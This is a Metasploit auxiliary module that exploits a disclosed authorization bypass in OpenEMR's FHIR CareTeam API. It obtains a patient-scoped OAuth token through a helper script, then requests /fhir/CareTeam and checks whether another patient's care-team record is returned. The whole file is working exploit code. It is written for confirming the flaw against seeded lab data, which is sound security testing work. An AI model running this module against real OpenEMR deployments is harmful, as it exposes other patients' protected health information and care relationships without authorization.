##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0 FHIR CareTeam Patient-Compartment Bypass',
        'Description' => %q{
          Authorization bypass / information disclosure (CWE-863/CWE-200) in the OpenEMR FHIR
          CareTeam resource prior to 8.0.0. FhirCareTeamService does NOT implement
          IPatientCompartmentResourceService, and its searchForOpenEMRRecords() calls
          CareTeamService::getAll($params, true) WITHOUT the third $puuidBind argument that would
          restrict results to a single patient. As a result, a patient-scoped FHIR token (issued
          via the patient-portal OAuth login with launch/patient + patient/CareTeam.read) is NOT
          confined to its own compartment: GET /fhir/CareTeam returns the CareTeam resources of
          ALL patients, exposing other patients' care-team structures and patient-provider
          relationships. This module mints a PATIENT-bound bearer for the portal patient
          (user_role=portal-api) via oauth_login.py, reads /fhir/CareTeam, and confirms a CareTeam
          belonging to a DIFFERENT patient (OTHER_MARKER) is returned alongside the token holder's
          own (OWN_MARKER). Read-only: an operator seeds throwaway care_teams rows for two patients.
        },
        'Author' => ['AMENDER', 'Rezwanul Haque'],
        'License' => MSF_LICENSE,
        'References' => [['CVE', '2026-24487'], ['URL', 'https://github.com/openemr/openemr/security/advisories/GHSA-4frq-f657-hwrc']],
        'DisclosureDate' => '2026-01-29',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'The base path to OpenEMR', '/']),
        OptString.new('APIBASE', [true, 'FHIR API base path', '/apis/default']),
        OptString.new('USERNAME', [true, 'Portal patient username (token holder)', 'amndrptB']),
        OptString.new('PASSWORD', [true, 'Portal patient password', '']),
        OptString.new('PORTAL_EMAIL', [true, 'Portal patient email (enforce_signin_email)', 'amndrptb@example.invalid']),
        OptString.new('OAUTHHOST', [true, 'Host used for the OAuth flow (must match site_addr_oath)', 'localhost']),
        OptString.new('OWN_MARKER', [true, 'team_name of the token holder\'s own CareTeam', 'AMNDRCTEAM-B-1002']),
        OptString.new('OTHER_MARKER', [true, 'team_name of ANOTHER patient\'s CareTeam (the compartment-leak proof)', 'AMNDRCTEAM-A-1001']),
        OptString.new('PYTHON', [true, 'Python interpreter with playwright', '/home/rezwan/openemr-lab/.amender-bvenv/bin/python']),
        OptString.new('HELPER', [true, 'Path to oauth_login.py bearer helper', '/home/rezwan/openemr-lab/src/oauth_login.py']),
        OptString.new('BEARER', [false, 'Optional pre-minted patient OAuth token (skips the helper)', ''])
      ]
    )
  end

  SCOPE = 'openid fhirUser offline_access launch/patient patient/CareTeam.read patient/Patient.read'.freeze

  def mint_bearer
    return datastore['BEARER'] unless datastore['BEARER'].to_s.empty?

    require 'open3'
    target = "http://#{datastore['OAUTHHOST']}:#{datastore['RPORT']}"
    cmd = [datastore['PYTHON'], datastore['HELPER'], '--target', target,
           '--user', datastore['USERNAME'], '--password', datastore['PASSWORD'],
           '--portal-email', datastore['PORTAL_EMAIL'],
           '--scope', SCOPE, '--patient', '--emit-token']
    print_status("Minting PATIENT-bound bearer for portal user '#{datastore['USERNAME']}' via oauth_login.py...")
    begin
      token, err, status = ::Open3.capture3(*cmd)
    rescue StandardError => e
      print_error("Could not run OAuth helper: #{e.message}")
      return nil
    end
    unless status.success?
      print_error("OAuth helper failed (exit #{status.exitstatus}): #{err.to_s.strip[0, 300]}")
      return nil
    end
    token = token.to_s.strip
    if token.empty?
      print_error('OAuth helper returned an empty token')
      return nil
    end
    print_good("Patient bearer minted (#{token.length} chars)")
    token
  end

  def run
    bearer = mint_bearer
    return if bearer.nil?

    res = send_request_cgi({
      'method' => 'GET',
      'uri' => normalize_uri(datastore['TARGETURI'], datastore['APIBASE'], 'fhir', 'CareTeam'),
      'headers' => { 'Authorization' => "Bearer #{bearer}", 'Accept' => 'application/json' }
    }, 60)
    unless res
      print_error('No response from /fhir/CareTeam')
      return
    end

    body = res.body.to_s
    own = body.include?(datastore['OWN_MARKER'])
    other = body.include?(datastore['OTHER_MARKER'])

    print_status("GET #{datastore['APIBASE']}/fhir/CareTeam -> HTTP #{res.code}, len=#{body.length}")
    print_status("own CareTeam present=#{own}, OTHER patient's CareTeam present=#{other}")

    if other && own
      print_good("CVE-2026-24487 confirmed - a patient-scoped token returned a CareTeam belonging to " \
                 "a DIFFERENT patient (#{datastore['OTHER_MARKER']}) in addition to its own. " \
                 "FhirCareTeamService does not implement IPatientCompartmentResourceService and calls " \
                 "CareTeamService::getAll(params, true) with no puuidBind, so patient-compartment " \
                 "filtering is skipped. Cross-compartment PHI disclosure.")
      report_vuln(host: rhost, port: rport, name: name, refs: references,
                  info: 'FHIR CareTeam patient-compartment bypass (patient token read another patient CareTeam)')
    elsif own
      print_error('Only the token holder\'s own CareTeam returned - compartment enforced (patched) or OTHER not seeded')
    else
      print_error("Not confirmed (HTTP #{res.code}; token may lack patient binding or CareTeam not seeded)")
    end
  end
end
